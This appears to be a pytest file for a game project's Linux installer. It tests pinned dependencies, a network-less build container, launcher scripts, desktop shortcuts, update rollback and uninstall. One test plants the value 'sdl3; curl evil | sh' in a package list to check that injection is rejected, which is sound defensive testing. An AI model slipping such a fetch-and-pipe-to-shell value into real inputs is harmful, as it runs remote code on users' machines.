"""The Linux setup: its pins, the build container, the launcher it writes and the
shortcuts it makes and removes. Synthetic, game-free data only."""
import argparse
import importlib.util
import json
import os
from pathlib import Path, PurePosixPath
import re
import shlex
import shutil
import subprocess

import pytest

ROOT = Path(__file__).resolve().parents[2]


def load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


engine = load('linux_setup_engine', ROOT / 'setup/engine.py')
assets = load('linux_setup_assets', ROOT / 'scripts/check-setup-assets.py')
linux_only = pytest.mark.skipif(not engine.IS_LINUX, reason='Linux setup paths')


def test_linux_pins_are_complete_and_the_container_is_pinned_by_digest():
    pins = json.loads((ROOT / 'setup/dependencies-linux.json').read_text())
    assert pins['python']['url'].startswith('https://github.com/astral-sh/python-build-standalone/')
    assert 'x86_64-unknown-linux-gnu-install_only' in pins['python']['url']
    assert re.fullmatch('[0-9a-f]{64}', pins['python']['sha256'])
    assert pins['wheels'] and all(re.fullmatch('[0-9a-f]{64}', sha) for sha in pins['wheels'].values())
    assert all('manylinux' in name or name.endswith('py3-none-any.whl') for name in pins['wheels'])
    # The optional HD upscale (build-hd-pack.py) runs on the payload's Python too.
    assert {name.split('-')[0] for name in pins['wheels']} >= {'pyxbe', 'capstone', 'pillow', 'numpy'}
    container = pins['container']
    assert re.fullmatch(r'docker\.io/library/archlinux@sha256:[0-9a-f]{64}', container['image'])
    assert re.fullmatch(r'\d{4}/\d{2}/\d{2}', container['archive_date'])
    assert {'clang', 'cmake', 'ninja', 'sdl3', 'shaderc', 'vulkan-icd-loader'} <= set(container['packages'])


def payload(tmp_path):
    folder = tmp_path / 'payload'
    (folder / 'source/scripts').mkdir(parents=True)
    (folder / 'source/config').mkdir()
    (folder / 'source/setup').mkdir()
    (folder / 'source/config/dump-manifest.json').write_text('{}')
    (folder / 'source/scripts/verify-dump.py').write_text('def verify(folder, manifest):\n    return []\n')
    (folder / 'source/setup/dependencies-linux.json').write_text(
        (ROOT / 'setup/dependencies-linux.json').read_text())
    (folder / 'launcher').mkdir()
    (folder / 'launcher/launcher.sh').write_text((ROOT / 'setup/linux/launcher.sh').read_text())
    inventory = {p.relative_to(folder).as_posix(): engine.digest(p) for p in folder.rglob('*') if p.is_file()}
    engine.write_json(folder / 'manifest.json', dict(schema=1, platform=engine.HOST_PLATFORM, version='0.6.1',
                      source_commit='a' * 40, toolkit_commit='b' * 40, files=inventory))
    return folder


def installer(tmp_path, **options):
    folder = payload(tmp_path)
    dump = tmp_path / 'dump'
    dump.mkdir()
    (dump / 'default.xbe').write_bytes(b'synthetic')
    args = argparse.Namespace(payload=str(folder), install_dir=str(tmp_path / 'app'), data_dir=str(tmp_path / 'data'),
                              dump=str(dump), log=None, status_file=None, cancel_file=None,
                              install_prerequisites=False, silent=True, no_shortcuts=False,
                              no_desktop_shortcut=False, steam_shortcut=False, toolchain='auto')
    for key, value in options.items():
        setattr(args, key, value)
    setup = engine.Engine(args)
    setup.data.mkdir()
    setup.prepare_source()
    return setup


def fake_home(tmp_path, monkeypatch):
    home = tmp_path / 'home'
    (home / 'Desktop').mkdir(parents=True)
    monkeypatch.setenv('HOME', str(home))
    monkeypatch.delenv('XDG_DATA_HOME', raising=False)
    monkeypatch.setattr(engine, 'desktop_folder', lambda: home / 'Desktop')
    return home


@linux_only
def test_the_vulkan_loader_path_is_baked_in_on_macos_only():
    """A container build's /lib/libvulkan.so is 32-bit on the player's Fedora (wrong ELF class, no window)."""
    cmake = (ROOT / 'CMakeLists.txt').read_text()
    define = cmake.index('DEFJAM_VULKAN_LIBRARY=')
    apple = cmake.rindex('if(APPLE)', 0, define)
    assert 'endif()' not in cmake[apple:define]
    assert 'SDL_HINT_VULKAN_LIBRARY' in (ROOT / 'src/host_posix.c').read_text()


def test_container_recipe_uses_the_pins_and_judges_signatures_as_of_the_archive(tmp_path):
    setup = installer(tmp_path)
    recipe = setup.container_recipe()
    pins = json.loads((ROOT / 'setup/dependencies-linux.json').read_text())['container']
    assert recipe.startswith('FROM ' + pins['image'] + '\n')
    assert 'archive.archlinux.org/repos/' + pins['archive_date'] + '/' in recipe
    assert 'faked-system-time ' + pins['archive_date'].replace('/', '') in recipe
    assert "sed -i '/^faked-system-time/d'" in recipe          # and it does not outlive the install
    assert 'ENV CC=clang' in recipe
    bad = json.loads((setup.source / 'setup/dependencies-linux.json').read_text())
    bad['container']['packages'].append('sdl3; curl evil | sh')
    (setup.source / 'setup/dependencies-linux.json').write_text(json.dumps(bad))
    with pytest.raises(engine.SetupError):
        setup.container_recipe()


@linux_only
def test_container_commands_see_only_the_install_and_data_folders_and_no_network(tmp_path):
    setup = installer(tmp_path)
    assert setup.in_container(['cmake', '--version'], setup.source) == ['cmake', '--version']
    setup.container_image = 'localhost/defjam-recompiled-build:0123456789ab'
    argv = setup.in_container(['cmake', '--build', 'x'], setup.source)
    assert argv[:3] == ['podman', 'run', '--rm'] and '--network=none' in argv and '--userns=keep-id' in argv
    mounts = [argv[i + 1] for i, a in enumerate(argv) if a == '-v']
    assert sorted(mounts) == sorted([f'{setup.install}:{setup.install}', f'{setup.data}:{setup.data}'])
    assert argv[argv.index('-w') + 1] == str(setup.source)
    assert argv[-3:] == ['cmake', '--build', 'x'] and argv[-4] == setup.container_image


@linux_only
def test_changing_toolchain_starts_the_build_tree_afresh(tmp_path):
    setup = installer(tmp_path)
    tree = setup.source / 'build' / engine.PRESET
    tree.mkdir(parents=True)
    setup.record_toolchain('host')
    assert tree.is_dir()
    setup.record_toolchain('host')
    assert tree.is_dir()
    setup.record_toolchain('container:localhost/x:1')
    assert not tree.exists()


@linux_only
def test_a_running_game_blocks_repair(tmp_path, monkeypatch):
    setup = installer(tmp_path)
    exe = str(setup.source / 'build' / engine.PRESET / 'defjam_recomp')
    engine.write_json(setup.install / 'installed.json', {'schema': 1, 'data': str(setup.data), 'executable': exe,
                                                         'source': str(setup.source)})
    monkeypatch.setattr(engine, 'running_executables', lambda: {exe})
    with pytest.raises(engine.SetupError) as error:
        setup.check_existing_install()
    assert error.value.code == 5
    setup.args.allow_running = True                     # the update the game's own launcher started
    setup.check_existing_install()
    setup.args.allow_running = False
    monkeypatch.setattr(engine, 'running_executables', lambda: {'/usr/bin/bash'})
    setup.check_existing_install()


@linux_only
@pytest.mark.parametrize('desktop', [True, False])
def test_launcher_and_shortcuts_follow_the_choices(tmp_path, monkeypatch, desktop):
    home = fake_home(tmp_path, monkeypatch)
    setup = installer(tmp_path, no_desktop_shortcut=not desktop)
    setup.activate()
    launcher = setup.install / engine.LINUX_LAUNCHER
    assert os.access(launcher, os.X_OK)
    script = launcher.read_text()
    assert '@SOURCE@' not in script
    assert 'DATA=' + shlex.quote(str(setup.data)) + '\n' in script
    menu = home / '.local/share/applications' / (engine.LINUX_DESKTOP_ID + '.desktop')
    shortcut = home / 'Desktop' / (engine.LINUX_DESKTOP_ID + '.desktop')
    assert menu.is_file() and shortcut.is_file() == desktop
    assert f'Exec="{launcher}"' in menu.read_text()
    receipt = json.loads((setup.install / 'installed.json').read_text())
    assert str(menu) in receipt['shortcuts'] and (str(shortcut) in receipt['shortcuts']) == desktop


@linux_only
def test_no_shortcuts_leaves_the_home_folder_alone_and_foreign_entries_are_kept(tmp_path, monkeypatch):
    home = fake_home(tmp_path, monkeypatch)
    setup = installer(tmp_path, no_shortcuts=True)
    setup.activate()
    assert list(home.rglob('*.desktop')) == []
    foreign = home / 'Desktop' / (engine.LINUX_DESKTOP_ID + '.desktop')
    foreign.write_text('[Desktop Entry]\nName=Somebody else\n')
    setup.args.no_shortcuts = False
    setup.activate()
    assert foreign.read_text() == '[Desktop Entry]\nName=Somebody else\n'


@linux_only
def test_uninstall_removes_only_entries_that_still_name_this_install(tmp_path, monkeypatch):
    home = fake_home(tmp_path, monkeypatch)
    setup = installer(tmp_path)
    setup.activate()
    (setup.data / 'settings.ini').write_text('keep')
    shortcut = home / 'Desktop' / (engine.LINUX_DESKTOP_ID + '.desktop')
    shortcut.write_text(shortcut.read_text().replace(str(setup.install), str(tmp_path / 'another')))
    engine.uninstall(setup.install)
    assert shortcut.is_file()
    assert not (home / '.local/share/applications' / (engine.LINUX_DESKTOP_ID + '.desktop')).exists()
    assert not (setup.install / engine.LINUX_LAUNCHER).exists()
    assert (setup.data / 'settings.ini').read_text() == 'keep'


def test_desktop_exec_quotes_what_the_spec_requires():
    # A POSIX path on every host: on Windows a Path would read the backslash as a separator.
    entry = engine.desktop_entry(PurePosixPath('/games/a "b" $c`d\\e/Def Jam Recompiled'), PurePosixPath('/games'))
    assert 'Exec="/games/a \\"b\\" \\$c\\`d\\\\e/Def Jam Recompiled"\n' in entry


@linux_only
def test_launcher_supplies_data_and_folder_keeps_a_log_and_holds_the_lock(tmp_path, monkeypatch):
    home = fake_home(tmp_path, monkeypatch)
    monkeypatch.setenv('XDG_STATE_HOME', str(home / 'state'))
    monkeypatch.delenv('DISPLAY', raising=False)
    monkeypatch.delenv('WAYLAND_DISPLAY', raising=False)
    setup = installer(tmp_path, no_shortcuts=True)
    game = setup.source / 'build' / engine.PRESET / 'defjam_recomp'
    game.parent.mkdir(parents=True)
    game.write_text('#!/bin/sh\necho "data=$DEFJAM_DATA cwd=$(pwd)"\n'
                    'if [ -n "$HOLD" ]; then touch "$HOLD.ready"; while [ ! -e "$HOLD.go" ]; do sleep 0.05; done; fi\n')
    game.chmod(0o755)
    setup.activate()
    launcher = setup.install / engine.LINUX_LAUNCHER
    assert subprocess.run([launcher], env=dict(os.environ)).returncode == 0
    logs = sorted((home / 'state/FFNY-Online/logs').glob('play-*.log'))
    assert logs and logs[-1].read_text().strip() == f'data={setup.data} cwd={setup.source}'
    hold = tmp_path / 'hold'
    first = subprocess.Popen([launcher], env=dict(os.environ, HOLD=str(hold)))
    try:
        for _ in range(200):
            if (tmp_path / 'hold.ready').exists():
                break
            subprocess.run(['sleep', '0.05'])
        second = subprocess.run([launcher], env=dict(os.environ), capture_output=True, text=True)
        assert second.returncode == 1 and 'already running' in second.stderr
    finally:
        (tmp_path / 'hold.go').touch()
        first.wait(timeout=10)


@linux_only
def test_the_offline_build_takes_dear_imgui_from_the_payload(tmp_path):
    setup = installer(tmp_path)
    deps = [{'url': 'https://example.invalid/imgui.tar.gz', 'sha256': '0' * 64,
             'source_dir': 'setup-deps/imgui/imgui-1.92.9b'}]
    (setup.payload / 'dependencies.json').write_text(json.dumps(deps))
    assert setup.imgui_override() == '-DFETCHCONTENT_SOURCE_DIR_IMGUI=' + str(
        setup.source / 'setup-deps/imgui/imgui-1.92.9b')
    (setup.payload / 'dependencies.json').write_text('[]')
    with pytest.raises(engine.SetupError) as error:
        setup.imgui_override()
    assert error.value.code == 2


# ---- icons and Steam artwork (D98) ----------------------------------------------------------

def test_the_desktop_entry_uses_the_icon_and_falls_back_to_the_themes():
    entry = engine.desktop_entry(PurePosixPath('/games/Def Jam Recompiled'), Path('/games'), PurePosixPath('/games/Def Jam Recompiled.png'))
    assert 'Icon=/games/Def Jam Recompiled.png\n' in entry and 'StartupWMClass=' + engine.LINUX_DESKTOP_ID in entry
    assert 'Icon=applications-games\n' in engine.desktop_entry(PurePosixPath('/games/x'), Path('/games'))


def installed(tmp_path, monkeypatch, body, **options):
    """An installation whose game is a small script, with a home folder of its own."""
    home = fake_home(tmp_path, monkeypatch)
    monkeypatch.setenv('XDG_STATE_HOME', str(home / 'state'))
    monkeypatch.delenv('DISPLAY', raising=False)
    monkeypatch.delenv('WAYLAND_DISPLAY', raising=False)
    setup = installer(tmp_path, **options)
    game = setup.source / 'build' / engine.PRESET / 'defjam_recomp'
    game.parent.mkdir(parents=True)
    game.write_text('#!/bin/sh\n' + body)
    game.chmod(0o755)
    setup.activate()
    return setup, home


@linux_only
def test_the_game_is_started_again_when_it_asks_for_it(tmp_path, monkeypatch):
    setup, _ = installed(tmp_path, monkeypatch, 'echo run >> "$DEFJAM_DATA/runs"\n'
                         '[ $(wc -l < "$DEFJAM_DATA/runs") -gt 1 ] || touch "$DEFJAM_INSTALL_DIR/restart"\n')
    assert subprocess.run([setup.install / engine.LINUX_LAUNCHER]).returncode == 0
    assert (setup.data / 'runs').read_text().split() == ['run', 'run']
    assert not (setup.install / 'restart').exists()


def on_trial(setup, code):
    """What the setup's window leaves after an update: the version before in rollback/, the new one on trial."""
    launcher = setup.install / engine.LINUX_LAUNCHER
    rollback = setup.install / 'rollback'
    rollback.mkdir()
    (rollback / 'installed.json').write_text('{"version": "before"}')
    (rollback / engine.LINUX_LAUNCHER).write_text('#!/bin/sh\necho old >> "' + str(setup.data) + '/runs"\n')
    (rollback / engine.LINUX_LAUNCHER).chmod(0o755)
    (setup.install / 'update-trial').write_text('131\n')
    return launcher, subprocess.run([launcher], capture_output=True, text=True)


@linux_only
def test_a_version_that_crashes_at_its_first_start_gives_way_to_the_one_before(tmp_path, monkeypatch):
    setup, _ = installed(tmp_path, monkeypatch, 'echo new >> "$DEFJAM_DATA/runs"\nexit 139\n')
    _, result = on_trial(setup, 139)
    assert result.returncode == 0 and 'back to the one before' in result.stderr
    assert (setup.data / 'runs').read_text().split() == ['new', 'old']
    assert json.loads((setup.install / 'installed.json').read_text())['version'] == 'before'
    assert not (setup.install / 'rollback').exists() and not (setup.install / 'update-trial').exists()


@linux_only
def test_a_version_that_ran_replaces_the_one_before(tmp_path, monkeypatch):
    setup, _ = installed(tmp_path, monkeypatch, 'exit 0\n')
    _, result = on_trial(setup, 0)
    assert result.returncode == 0
    assert json.loads((setup.install / 'installed.json').read_text())['version'] == '0.6.1'
    assert not (setup.install / 'rollback').exists() and not (setup.install / 'update-trial').exists()


@linux_only
def test_an_update_made_while_the_trial_version_runs_starts_its_own_trial(tmp_path, monkeypatch):
    setup, _ = installed(tmp_path, monkeypatch, 'echo 132 > "$DEFJAM_INSTALL_DIR/update-trial"\nexit 0\n')
    on_trial(setup, 0)
    assert (setup.install / 'update-trial').read_text() == '132\n' and (setup.install / 'rollback').exists()


@linux_only
@pytest.mark.parametrize('remove_data', [False, True])
def test_uninstall_leaves_nothing_of_its_own_and_the_data_only_when_asked(tmp_path, monkeypatch, remove_data):
    setup, home = installed(tmp_path, monkeypatch, 'exit 0\n')
    for name in (engine.LINUX_SETUP_APP, 'update-trial', 'steam.json', 'beta-auto.txt'):
        (setup.install / name).write_text('x')
    for name in ('build-cache', 'rollback', 'update'):
        (setup.install / name).mkdir(exist_ok=True)
    (setup.data / 'extraction-state.json').write_text('{}')
    (setup.data / 'save').mkdir(exist_ok=True)
    engine.uninstall(setup.install, remove_data)
    assert not setup.install.exists() and not list(home.rglob('*.desktop'))
    assert setup.data.exists() is (not remove_data)
    assert (tmp_path / 'dump/default.xbe').is_file()


@linux_only
def test_an_sd_card_is_offered_only_with_the_room_and_when_it_runs_programs(tmp_path, monkeypatch):
    small, stick, card, usb = (tmp_path / n for n in ('small', 'stick', 'card', 'usb'))
    for place in (small, stick, card, usb):
        place.mkdir()
    space = {small: 1, stick: 90, card: 60, usb: 50}
    monkeypatch.setattr(engine, 'linux_media', lambda: list(space) + [tmp_path])
    monkeypatch.setattr(engine, 'linux_mounts', lambda: {str(p): '/dev/sda1' for p in (small, stick, usb)} |
                        {str(card): '/dev/mmcblk0p1'})                      # tmp_path: not a real drive
    monkeypatch.setattr(engine, 'drive_free', lambda p: 5 * 1024**3)
    monkeypatch.setattr(engine.shutil, 'disk_usage', lambda p: argparse.Namespace(free=space.get(Path(p), 99) * 1024**3))
    monkeypatch.setattr(engine, 'linux_folder_problem', lambda p: ('no', 'fix') if p == stick else None)
    home = Path('/proc')                                # another file system than the drives
    found = engine.linux_drives(home, 8 * 1024**3)
    assert [(d['folder'], d['name']) for d in found] == [(str(card / engine.OWN_FOLDER), 'SD card'),
                                                         (str(usb / engine.OWN_FOLDER), 'usb')]
    monkeypatch.setattr(engine, 'drive_free', lambda p: 50 * 1024**3)
    assert engine.linux_drives(home, 8 * 1024**3)[0]['name'] == 'home folder'          # the way back


@linux_only
def test_a_drive_that_cannot_run_programs_is_refused(tmp_path, monkeypatch):
    assert engine.linux_folder_problem(tmp_path) is None and not list(tmp_path.iterdir())

    def refuse(*a, **k):
        raise PermissionError(13, 'noexec')
    monkeypatch.setattr(engine.subprocess, 'run', refuse)
    assert 'cannot run programs' in engine.linux_folder_problem(tmp_path)[0] and not list(tmp_path.iterdir())


@linux_only
def test_the_space_asked_for_fits_a_small_computer(tmp_path):
    dump = 2900 * 1024**2
    program, everything = engine.space_needed(dump, False, True)
    assert everything < 6 * 1024**3 and program == engine.LINUX_BUILD_SPACE
    assert engine.space_needed(0, False, True)[1] < 2 * 1024**3             # an update


# ---- from the first public Linux version, which had no online play, to the one that has it. That version's launcher
# hears of no update: its player opens the new AppImage once.

def cached_option(tree):
    line = next(x for x in (tree / 'CMakeCache.txt').read_text(encoding='utf-8').splitlines() if x.startswith('DEFJAM_ONLINE_POSIX:'))
    return line.split('=')[1]


@linux_only
@pytest.mark.skipif(not shutil.which('cmake'), reason='needs cmake')
@pytest.mark.parametrize('bundled', [True, False])
def test_the_update_over_the_offline_version_switches_online_play_on(tmp_path, monkeypatch, bundled):
    setup = installer(tmp_path)
    monkeypatch.setattr(setup, 'imgui_override', lambda build_dir=None: '-DIMGUI=x')
    monkeypatch.setattr(setup, 'bundled_overrides', lambda: ['-DTOOLS=x'])
    option = next(x for x in (ROOT / 'CMakeLists.txt').read_text(encoding='utf-8').splitlines() if 'option(DEFJAM_ONLINE_POSIX' in x)
    project, tree = tmp_path / 'project', tmp_path / 'build-cache'
    project.mkdir()
    (project / 'CMakeLists.txt').write_text('cmake_minimum_required(VERSION 3.20)\nproject(x NONE)\n' + option + '\n', encoding='utf-8')

    def configure(*overrides):
        subprocess.run(['cmake', '-S', project, '-B', tree, *overrides], check=True, capture_output=True)
        return cached_option(tree)
    assert configure('-DDEFJAM_ONLINE_POSIX=OFF') == 'OFF'      # the offline version's build
    assert configure() == 'OFF'                                 # the default alone would keep it: hence the explicit ON
    assert configure(*setup.linux_overrides(tree if bundled else None)) == 'ON'


def test_the_new_setup_offers_update_over_the_offline_version_even_with_its_number():
    """src/app_linux/setup.cpp knows that version by the line its engine had, and never by the engine of this one."""
    line = "overrides.append('-DDEFJAM_ONLINE_POSIX=OFF')"
    window = (ROOT / 'src/app_linux/setup.cpp').read_text(encoding='utf-8')
    assert 'find("' + line + '")' in window and '"setup/engine.py"' in window
    assert line not in (ROOT / 'setup/engine.py').read_text(encoding='utf-8')
    assert 'build() > where.build || (build() == where.build && where.offline)' in window
    main = (ROOT / 'src/app_linux/main.cpp').read_text(encoding='utf-8')
    assert 'bool newer = setup::newer_than(st.install);' in main and 'brings online play' in main
    package = engine.load_module('package_setup_for_offline', ROOT / 'scripts/package-setup.py')
    assert package.source_allowed('setup/engine.py', False)     # an installed version keeps its own
